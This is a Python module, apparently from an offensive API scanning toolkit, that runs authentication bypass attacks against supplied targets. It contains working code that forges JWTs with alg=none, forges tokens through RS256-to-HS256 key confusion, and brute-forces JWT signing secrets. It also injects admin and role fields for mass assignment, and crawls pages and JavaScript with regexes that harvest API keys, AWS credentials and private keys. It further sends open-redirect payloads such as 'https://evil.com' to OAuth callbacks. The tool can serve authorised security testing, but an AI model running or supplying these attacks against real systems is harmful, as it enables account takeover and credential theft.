#!/usr/bin/env python3
"""
api_auth_bypass.py - API Authentication Bypass Attack Chains

Covers:
- JWT algorithm confusion (none/RS256→HS256)
- JWT secret bruteforce
- Missing auth header bypass
- HTTP method override bypass
- Mass assignment / parameter pollution
- API key exposure in JS/responses
- OAuth token leaks & redirect abuse
"""

import requests
import base64
import json
import hmac
import hashlib
import re
import sys
from urllib.parse import urljoin, urlparse
from typing import List, Dict, Optional

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []

# ─────────────────────────────────────────────────────────
# API key / secret patterns
# ─────────────────────────────────────────────────────────

API_KEY_PATTERNS = [
    # Generic API key / secret assignments
    r'(?i)(api[_-]?key|apikey|api[_-]?secret|token)\s*[:=]\s*["\']?([A-Za-z0-9\-_]{20,})',
    # Bearer tokens
    r'(?i)(Authorization:\s*Bearer\s+)([A-Za-z0-9\-_\.]+)',
    # AWS credentials
    r'(?i)(aws_access_key_id|aws_secret_access_key)\s*[:=]\s*([A-Za-z0-9/+]{20,})',
    # Private / secret keys
    r'(?i)(private[_-]?key|secret[_-]?key)\s*[:=]\s*["\']?([A-Za-z0-9\-_]{20,})',
    # Ethereum private keys (filtered upstream by defi.py's validator)
    r'0x[a-fA-F0-9]{64}',
    # JWT tokens — header.payload.signature (base64url)
    r'\b(eyJ[A-Za-z0-9_\-]+\.eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)\b',
    # JWT in access_token / id_token / jwt / bearer fields
    r'(?i)(?:access[_-]?token|id[_-]?token|jwt|bearer)["\']?\s*[:=]\s*["\']?(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)',
]



def finding(severity, title, url, detail, evidence=""):
    f = {
        "module": "api_auth_bypass",
        "severity": severity,
        "title": title,
        "url": url,
        "detail": detail,
        "evidence": evidence
    }
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m", "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title} → {url}")
    if evidence:
        print(f"   {evidence[:200]}")


def _b64url_decode(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)

def _b64url_encode(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


# ─────────────────────────────────────────────────────────
# JWT Attacks
# ─────────────────────────────────────────────────────────

def jwt_none_alg(token: str) -> str:
    """Craft a JWT with alg=none, signature stripped."""
    parts = token.split(".")
    if len(parts) != 3:
        return token
    header = json.loads(_b64url_decode(parts[0]))
    header["alg"] = "none"
    new_header = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    return f"{new_header}.{parts[1]}."


def jwt_hs256_confusion(token: str, public_key: str) -> str:
    """RS256 → HS256 confusion: sign with public key as HMAC secret."""
    parts = token.split(".")
    if len(parts) != 3:
        return token
    header = json.loads(_b64url_decode(parts[0]))
    header["alg"] = "HS256"
    new_header = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    msg = f"{new_header}.{parts[1]}".encode()
    sig = hmac.new(public_key.encode(), msg, hashlib.sha256).digest()
    return f"{new_header}.{parts[1]}.{_b64url_encode(sig)}"


def jwt_bruteforce(token: str, wordlist: List[str]) -> Optional[str]:
    """Bruteforce HS256 JWT secret."""
    parts = token.split(".")
    if len(parts) != 3:
        return None
    msg = f"{parts[0]}.{parts[1]}".encode()
    sig = _b64url_decode(parts[2])
    for secret in wordlist:
        candidate = hmac.new(secret.encode(), msg, hashlib.sha256).digest()
        if candidate == sig:
            return secret
    return None


def test_jwt_bypass(url: str, token: str, session: requests.Session):
    """Test JWT auth bypass variants against a protected endpoint."""
    headers_base = {"Authorization": f"Bearer {token}"}

    # Baseline
    r = session.get(url, headers=headers_base, verify=False, timeout=10)
    baseline_len = len(r.text)
    baseline_code = r.status_code

    # none alg
    forged = jwt_none_alg(token)
    r2 = session.get(url, headers={"Authorization": f"Bearer {forged}"}, verify=False, timeout=10)
    if r2.status_code == baseline_code and abs(len(r2.text) - baseline_len) < 100:
        finding("CRITICAL", "JWT alg=none bypass accepted",
                url, "Server accepted token with alg=none", r2.text[:300])

    # No token
    r3 = session.get(url, verify=False, timeout=10)
    if r3.status_code not in [401, 403]:
        finding("HIGH", "Auth endpoint reachable without token",
                url, f"HTTP {r3.status_code} without Authorization header", r3.text[:200])


# ─────────────────────────────────────────────────────────
# Method Override Bypass
# ─────────────────────────────────────────────────────────

OVERRIDE_HEADERS = [
    "X-HTTP-Method-Override",
    "X-Method-Override",
    "X-HTTP-Method",
    "_method",
]

def test_method_override(url: str, session: requests.Session):
    """Test HTTP method override with differential evidence.

    Firing on any non-404/405 is too loose: SPAs return 200 for every
    method. Fire only when the response is JSON AND contains explicit
    evidence the override was honored (method name echoed, a
    delete/remove success flag, or a status only a DELETE would produce).
    """
    for h in OVERRIDE_HEADERS:
        try:
            r = session.post(url, headers={h: "DELETE"}, verify=False, timeout=10)
        except Exception:
            continue
        if r.status_code in (404, 405, 501):
            continue
        ct = r.headers.get("Content-Type", "").lower()
        if "json" not in ct:
            continue
        try:
            data = r.json()
        except Exception:
            continue
        if not isinstance(data, (dict, list)):
            continue

        # Look for explicit method-acknowledgement in the response
        blob = (repr(data) + " " + r.text).lower()
        ack_tokens = [
            "deleted", "removed", "destroyed",
            '"method":"delete"', "'method': 'delete'",
            '"deleted":true', '"success":true',
            "delete_success",
        ]
        if any(tok in blob for tok in ack_tokens):
            finding("MEDIUM", f"HTTP method override via {h}",
                    url, f"POST with {h}:DELETE -> {r.status_code}",
                    r.text[:300])
        # Also: 204 No Content with no body is a valid method-override signature
        elif r.status_code == 204:
            finding("MEDIUM", f"HTTP method override via {h} (204 No Content)",
                    url, f"POST with {h}:DELETE -> 204",
                    "Server honored override (204 No Content on POST)")

def scan_response_for_keys(url: str, text: str):
    for pattern in API_KEY_PATTERNS:
        matches = re.findall(pattern, text)
        for m in matches:
            secret = m if isinstance(m, str) else m[-1]
            finding("HIGH", "API key/secret exposed in response",
                    url, f"Pattern matched: {pattern[:50]}", secret[:80])


def crawl_js_for_keys(url: str, session: requests.Session):
    """Fetch a page and its JS files, hunt for hardcoded keys."""
    try:
        r = session.get(url, verify=False, timeout=10)
        scan_response_for_keys(url, r.text)

        # Find script tags
        scripts = re.findall(r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']', r.text)
        for src in scripts[:20]:
            js_url = urljoin(url, src)
            try:
                rj = session.get(js_url, verify=False, timeout=10)
                scan_response_for_keys(js_url, rj.text)
            except Exception:
                pass
    except Exception as e:
        pass


# ─────────────────────────────────────────────────────────
# Mass Assignment / Parameter Pollution
# ─────────────────────────────────────────────────────────

PRIV_PARAMS = ["isAdmin", "is_admin", "admin", "role", "privilege", "superuser",
               "user_type", "accountType", "permissions", "verified", "active"]

def test_mass_assignment(url: str, session: requests.Session, existing_body: dict = None):
    """Inject privilege escalation params. Fire only when the server echoes
    the EXACT field:value pair in a JSON response (not a substring match)."""
    base_body = existing_body or {"username": "testuser", "email": "test@test.com"}

    def _check(obj, field, value):
        if isinstance(obj, dict):
            if field in obj and obj[field] == value:
                return True
            return any(_check(v, field, value) for v in obj.values())
        if isinstance(obj, list):
            return any(_check(v, field, value) for v in obj)
        return False

    for param in PRIV_PARAMS:
        payload = {**base_body, param: True}
        try:
            r = session.post(url, json=payload, verify=False, timeout=10)
        except Exception:
            continue
        if r.status_code not in (200, 201):
            continue
        ct = r.headers.get("Content-Type", "").lower()
        if "json" not in ct:
            continue
        try:
            data = r.json()
        except Exception:
            continue
        if _check(data, param, True):
            finding("HIGH", f"Mass assignment: {param}=True echoed in response",
                    url, f"POST {{{param}: true}} -> response contains {param}=true",
                    r.text[:300])

def test_oauth_redirect(base_url: str, session: requests.Session):
    """Test open redirect in OAuth callback."""
    payloads = [
        "https://evil.com",
        "//evil.com",
        "https://trusted.com.evil.com",
        "javascript:alert(1)",
    ]
    oauth_paths = ["/oauth/callback", "/auth/callback", "/login/oauth/callback",
                   "/connect/callback", "/api/auth/callback"]

    for path in oauth_paths:
        url = urljoin(base_url, path)
        for redirect in payloads:
            try:
                r = session.get(f"{url}?redirect_uri={redirect}&code=test",
                                verify=False, timeout=10, allow_redirects=False)
                loc = r.headers.get("Location", "")
                if "evil.com" in loc:
                    finding("HIGH", "OAuth open redirect",
                            url, f"redirect_uri={redirect} accepted", f"Location: {loc}")
            except Exception:
                pass


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], jwt_token: str = None, wordlist_path: str = None):
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)",
        "Accept": "application/json"
    })

    wordlist = []
    if wordlist_path:
        try:
            wordlist = open(wordlist_path).read().splitlines()
        except Exception:
            pass

    for target in targets:
        ok, reason = probe_reachable(session, target)
        if not ok:
            unreachable_report(__name__, target, reason)
            continue

        print(f"\n\033[1;35m[*] API Auth Bypass → {target}\033[0m")

        crawl_js_for_keys(target, session)
        test_method_override(target, session)
        test_mass_assignment(target, session)
        test_oauth_redirect(target, session)

        if jwt_token:
            test_jwt_bypass(target, jwt_token, session)
            if wordlist:
                secret = jwt_bruteforce(jwt_token, wordlist)
                if secret:
                    finding("CRITICAL", "JWT secret cracked",
                            target, f"Secret: {secret}", "")

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
